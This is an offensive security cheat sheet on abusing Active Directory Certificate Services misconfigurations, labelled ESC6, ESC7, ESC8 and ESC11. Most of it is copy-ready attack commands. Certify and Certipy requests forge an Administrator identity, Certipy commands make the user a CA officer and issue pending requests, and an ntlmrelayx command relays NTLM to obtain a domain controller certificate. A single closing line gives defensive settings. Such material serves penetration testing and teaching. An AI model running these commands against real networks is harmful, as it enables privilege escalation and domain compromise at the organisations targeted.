# ESC6–ESC8 & ESC11 (CA & Relay Abuse)

---

## ESC6 — `EDITF_ATTRIBUTESUBJECTALTNAME2`

When the CA itself has the `EDITF_ATTRIBUTESUBJECTALTNAME2` flag enabled, requesters can specify a Subject Alternative Name (SAN) on **any** Client Authentication template (e.g., `User`), turning it into ESC1.

{% tabs %}
{% tab title="Windows (Certify)" %}
```cmd
Certify.exe request /ca:<CA_HOST>\<CA_NAME> /template:User /altname:Administrator@<DOMAIN>
```
{% endtab %}
{% tab title="Linux (Certipy)" %}
```bash
certipy req -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ca '<CA_NAME>' -target <CA_HOST> \
  -template User -upn Administrator@<DOMAIN>
```
{% endtab %}
{% endtabs %}

---

## ESC7 — Vulnerable CA ACL (`ManageCA` / `ManageCertificates`)

- **`ManageCA`:** Can add self as a CA Officer (`ManageCertificates`) and enable vulnerable templates such as `SubCA`.
- **`ManageCertificates`:** Can approve pending certificate requests.

```bash
# Add self as CA Officer (requires ManageCA)
certipy ca -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ca '<CA_NAME>' -target <CA_HOST> -add-officer '<USER>'

# Issue a pending request by ID (requires ManageCertificates / Officer)
certipy ca -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ca '<CA_NAME>' -target <CA_HOST> -issue-request <REQ_ID>
```

---

## ESC8 — HTTP Web Enrollment NTLM Relay

If AD CS exposes `/certsrv/certfnsh.asp` over HTTP (or HTTPS without EPA), inbound NTLM authentication (e.g., from a coerced computer or DC) can be relayed to request a certificate for that identity.

```bash
impacket-ntlmrelayx -t http://<CA_HOST>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
```

---

## ESC11 — ICPR RPC Relay

If the CA does not enforce packet privacy (`IF_ENFORCEENCRYPTICERTREQUEST` disabled), NTLM authentication can be relayed over RPC to the ICPR endpoint using `ntlmrelayx` (`rpc://<CA_HOST>` with `--icpr`).

**Defense:** Disable HTTP Web Enrollment or enforce **HTTPS + EPA**, enable `IF_ENFORCEENCRYPTICERTREQUEST`, and disable `EDITF_ATTRIBUTESUBJECTALTNAME2`.

